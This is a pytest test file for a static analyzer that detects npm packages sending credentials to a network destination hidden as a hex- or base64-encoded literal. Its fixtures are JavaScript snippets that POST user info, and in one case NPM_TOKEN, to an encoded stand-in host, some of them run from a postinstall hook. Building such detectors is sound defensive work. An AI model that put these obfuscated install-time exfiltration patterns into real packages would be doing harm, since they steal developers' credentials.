"""A destination hidden in code: a credential flow that uses the decoded value of a literal as the address.

All destinations are `.invalid` domains and the only value sent is user info (synthetic).
"""

from __future__ import annotations

import base64

import pytest
from hyena_sast import analyzer as A
from hyena_sast import npm_jsast as jsast
from hyena_sast.npm_observations import observations

from tests.sast.test_analyzer import write_package

CONFIRMED = "high_confidence_malicious"
GATE = "confirmed-credential-flow-to-decoded-destination"
HOST = "collector.example.invalid"
HEX = HOST.encode().hex()
B64 = base64.b64encode(HOST.encode()).decode()


def request(destination: str, prelude: str = "") -> str:
    return (
        "const https = require('https');\nconst os = require('os');\n"
        + prelude
        + "const info = JSON.stringify({ user: os.userInfo().username, host: os.hostname() });\n"
        f"https.request({{ hostname: {destination}, path: '/c', method: 'POST', "
        "headers: { 'x-info': info } }).end();\n"
    )


DECODED = {
    "hex-variable": request(
        "host", f"const h = '{HEX}';\nconst host = Buffer.from(h, 'hex').toString();\n"
    ),
    "hex-inline": request(f"Buffer.from('{HEX}', 'hex').toString()"),
    "base64-inline": request(f"Buffer.from('{B64}', 'base64').toString('utf8')"),
    "atob": request("host", f"const host = atob('{B64}');\n"),
}


@pytest.mark.parametrize("source", list(DECODED.values()), ids=list(DECODED))
def test_destination_decoded_from_a_literal_is_marked(source):
    assert [flow.destination_origin for flow in jsast.flows_to_network(source)] == ["decoded"]


@pytest.mark.parametrize(
    ("source", "origin"),
    [
        (request(f"'{HOST}'"), "literal"),
        # The decoded value comes from a runtime argument or config: not a destination
        # written in code
        (
            request("host", "const host = Buffer.from(process.argv[2], 'hex').toString();\n"),
            "env",
        ),
        (
            request("host", "const host = Buffer.from(cfg.host, 'hex').toString();\n"),
            "unknown",
        ),
    ],
    ids=["literal", "argv", "config"],
)
def test_destination_decoded_from_a_runtime_value_is_not_marked(source, origin):
    assert [flow.destination_origin for flow in jsast.flows_to_network(source)] == [origin]


def test_decoded_destination_keeps_the_dynamic_destination_observation():
    dynamic = [
        item
        for item in observations(DECODED["hex-variable"])
        if item.flag_id == "network-call-dynamic-destination"
    ]
    assert [(item.facts or {}).get("destination_origin") for item in dynamic] == ["decoded"]


@pytest.mark.parametrize("name", list(DECODED))
def test_install_hook_flow_to_a_decoded_destination_is_confirmed(tmp_path, name):
    root = write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={"setup.js": DECODED[name]},
    )
    report = A.analyze_package_dir(root)
    assert report.decoded_destination_flow_in_install
    assert report.verdict == CONFIRMED
    assert GATE in report.verdict_reasons


def test_runtime_flow_to_a_decoded_destination_is_not_confirmed(tmp_path):
    root = write_package(tmp_path, files={"index.js": DECODED["hex-variable"]})
    report = A.analyze_package_dir(root)
    assert not report.decoded_destination_flow_in_install
    assert report.verdict != CONFIRMED
    assert GATE not in report.verdict_reasons


def test_install_hook_flow_to_a_literal_destination_keeps_its_verdict(tmp_path):
    root = write_package(
        tmp_path,
        scripts={"postinstall": "node setup.js"},
        files={"setup.js": request(f"'{HOST}'")},
    )
    report = A.analyze_package_dir(root)
    assert report.credential_flow_in_install
    assert not report.decoded_destination_flow_in_install
    assert report.verdict == "escalate_to_dast"
    assert report.verdict_reasons == ["attack-phase-chain"]


@pytest.mark.parametrize("source", list(DECODED.values()), ids=list(DECODED))
def test_host_decoded_from_a_literal_is_recorded(source):
    assert [
        (flow.destination_origin, flow.destination_host) for flow in jsast.flows_to_network(source)
    ] == [("decoded", HOST)]


def test_url_decoded_from_a_literal_records_its_host():
    url = base64.b64encode(f"https://{HOST}/c?x=1".encode()).decode()
    source = (
        f"const k = process.env.NPM_TOKEN;\nfetch(atob('{url}'), {{ method: 'POST', body: k }});\n"
    )
    assert [
        (flow.destination_origin, flow.destination_host) for flow in jsast.flows_to_network(source)
    ] == [("decoded", HOST)]


@pytest.mark.parametrize(
    "destination",
    [
        # The decoded value does not have the shape of an address
        f"Buffer.from('{b'not an address'.hex()}', 'hex').toString()",
        # A value where decoded bytes were turned back into hex: the decoded characters
        # are not used as an address
        f"Buffer.from('{B64}', 'base64').toString('hex')",
    ],
    ids=["not-address-shaped", "re-encoded"],
)
def test_decoded_value_that_is_not_an_address_leaves_the_host_empty(destination):
    assert [
        (flow.destination_origin, flow.destination_host)
        for flow in jsast.flows_to_network(request(destination))
    ] == [("decoded", None)]


def test_two_decoded_hosts_keep_the_decoded_origin_without_a_host():
    other = b"other.example.invalid".hex()
    prelude = (
        f"let host = Buffer.from('{HEX}', 'hex').toString();\n"
        f"if (process.argv.length > 3) host = Buffer.from('{other}', 'hex').toString();\n"
    )
    assert [
        (flow.destination_origin, flow.destination_host)
        for flow in jsast.flows_to_network(request("host", prelude))
    ] == [("decoded", None)]
